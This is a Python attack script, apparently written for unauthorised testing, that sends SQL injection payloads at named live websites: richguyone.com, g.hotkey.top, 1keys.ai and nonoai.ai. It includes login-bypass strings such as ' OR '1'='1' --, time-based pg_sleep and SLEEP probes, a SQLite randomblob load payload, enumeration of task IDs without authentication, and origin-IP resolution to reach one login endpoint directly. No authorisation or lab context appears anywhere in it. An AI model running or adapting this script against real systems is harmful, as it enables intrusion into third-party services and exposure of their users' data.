#!/usr/bin/env python3
# SQLi probe 245726: richguyone portal + g.hotkey.top login + 1keys + nonoai
import json, time, subprocess

UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUTF='sqli245726_out.txt'
lines=[]
def w(s):
    print(s, flush=True); lines.append(s)
    try: open(OUTF,'w').write("\n".join(lines)+"\n")
    except Exception: pass

def curl(method, url, data=None, headers=None, resolve=None, timeout=25):
    cmd=['curl','-sS','-m',str(timeout),'-X',method,'-H','User-Agent: '+UA,'-w','\n__META__ %{http_code} %{time_total}']
    if resolve: cmd += ['--resolve', resolve]
    if data is not None:
        cmd += ['-H','Content-Type: application/json','--data-binary',json.dumps(data)]
    for h in (headers or []): cmd += ['-H',h]
    cmd.append(url)
    t0=time.time()
    try:
        r=subprocess.run(cmd,capture_output=True,timeout=timeout+15)
        out=r.stdout.decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e), time.time()-t0
    if '\n__META__ ' in out:
        body,_,meta=out.rpartition('\n__META__ ')
        p=meta.split()
        code=int(p[0]) if p and p[0].isdigit() else 0
        dt=float(p[1]) if len(p)>1 else 0.0
        return code, body.strip()[:400], dt
    return -2, out[:300], time.time()-t0

def show(tag, st, b, dt):
    w(f"[{tag}] {st} {dt:.2f}s :: {b[:300]!r}")

RG='https://richguyone.com'
w("SQLI245726 START " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))

# --- richguyone: kvtgemeni google status unauth taskId ---
for t in ['ch92vtgemini','xazure','mazuregpt','gcp300','laws','bazure']:
    st,b,dt=curl('GET', RG+'/api/kvtgemeni/google/status?taskId='+t)
    show('kv_status '+t, st,b,dt)
    time.sleep(1)

# SQLi in taskId
pl = [
 ("valid_quote", "ch92vtgemini'"),
 ("true", "ch92vtgemini' AND '1'='1' -- "),
 ("false", "ch92vtgemini' AND '1'='2' -- "),
 ("or_true", "zzz' OR '1'='1' -- "),
 ("sub", "ch92vtgemini' AND 1=1 -- "),
 ("subf", "ch92vtgemini' AND 1=2 -- "),
]
for tag,val in pl:
    import urllib.parse
    st,b,dt=curl('GET', RG+'/api/kvtgemeni/google/status?taskId='+urllib.parse.quote(val,safe=''))
    show('kv_sqli '+tag, st,b,dt)
    time.sleep(1)

# --- richguyone: tickets/public lookup SQLi ---
st,b,dt=curl('GET', RG+'/api/tickets/public?action=challenge')
show('tickets_challenge', st,b,dt)
time.sleep(1)
lk = [
 ("base", {"ticketNo":"1","accessKey":"x"}),
 ("q_t", {"ticketNo":"' OR '1'='1' -- ","accessKey":"x"}),
 ("q_t2", {"ticketNo":"1' OR '1'='1' -- ","accessKey":"x"}),
 ("q_a", {"ticketNo":"1","accessKey":"' OR '1'='1' -- "}),
 ("q_t3", {"ticketNo":"' OR 1=1 -- ","accessKey":"x"}),
 ("q_t4", {"ticketNo":"1' -- ","accessKey":"x"}),
]
for tag,d in lk:
    d=dict(d); d["action"]="lookup"
    st,b,dt=curl('POST', RG+'/api/tickets/public', data=d)
    show('ticket_lookup '+tag, st,b,dt)
    time.sleep(1)

# --- g.hotkey.top login via origin resolve ---
GH='https://g.hotkey.top'
RES='g.hotkey.top:443:205.209.110.82'
def ghlogin(tag,u,p='x'):
    st,b,dt=curl('POST', GH+'/api/login', data={'username':u,'password':p}, resolve=RES, headers=['Origin: '+GH,'Referer: '+GH+'/'])
    show('gh '+tag, st,b,dt)
    time.sleep(2.0)
st,b,dt=curl('GET', GH+'/api/health', resolve=RES); show('gh health',st,b,dt)
ghlogin('base_noexist','zz_nouser_245726')
ghlogin('base_admin','admin')
ghlogin('sqli_admin_comment',"admin' -- ")
ghlogin('pg_sleep3',"zz' AND (SELECT 1 FROM pg_sleep(3)) IS NOT NULL -- ")
ghlogin('pg_sleep3b',"zz'||(SELECT '' FROM pg_sleep(3))||'")
ghlogin('quote_only',"zz'")

# --- 1keys.ai login timing ---
K='https://1keys.ai'
def klogin(tag,u,p='x'):
    st,b,dt=curl('POST', K+'/api/auth/login', data={'username':u,'password':p}, headers=['Origin: '+K,'Referer: '+K+'/'])
    show('1keys '+tag, st,b,dt)
    time.sleep(1.5)
klogin('base_admin','admin')
klogin('pg_sleep',"admin' AND (SELECT 1 FROM pg_sleep(3))=1 -- ")
klogin('sqlite_heavy',"admin' AND randomblob(400000000) -- ")
klogin('mysql_sleep',"admin' AND SLEEP(3) -- ")
klogin('or_true',"' OR '1'='1' -- ")

# --- nonoai.ai login ---
N='https://nonoai.ai'
st,b,dt=curl('GET', N+'/api/health'); show('nonoai health',st,b,dt)
for tag,u in [('base','admin'),('quote',"admin' -- "),('or',"' OR '1'='1' -- ")]:
    st,b,dt=curl('POST', N+'/api/login', data={'username':u,'password':'x'}, headers=['Origin: '+N,'Referer: '+N+'/'])
    show('nonoai '+tag, st,b,dt); time.sleep(1.5)

w("SQLI245726 DONE " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
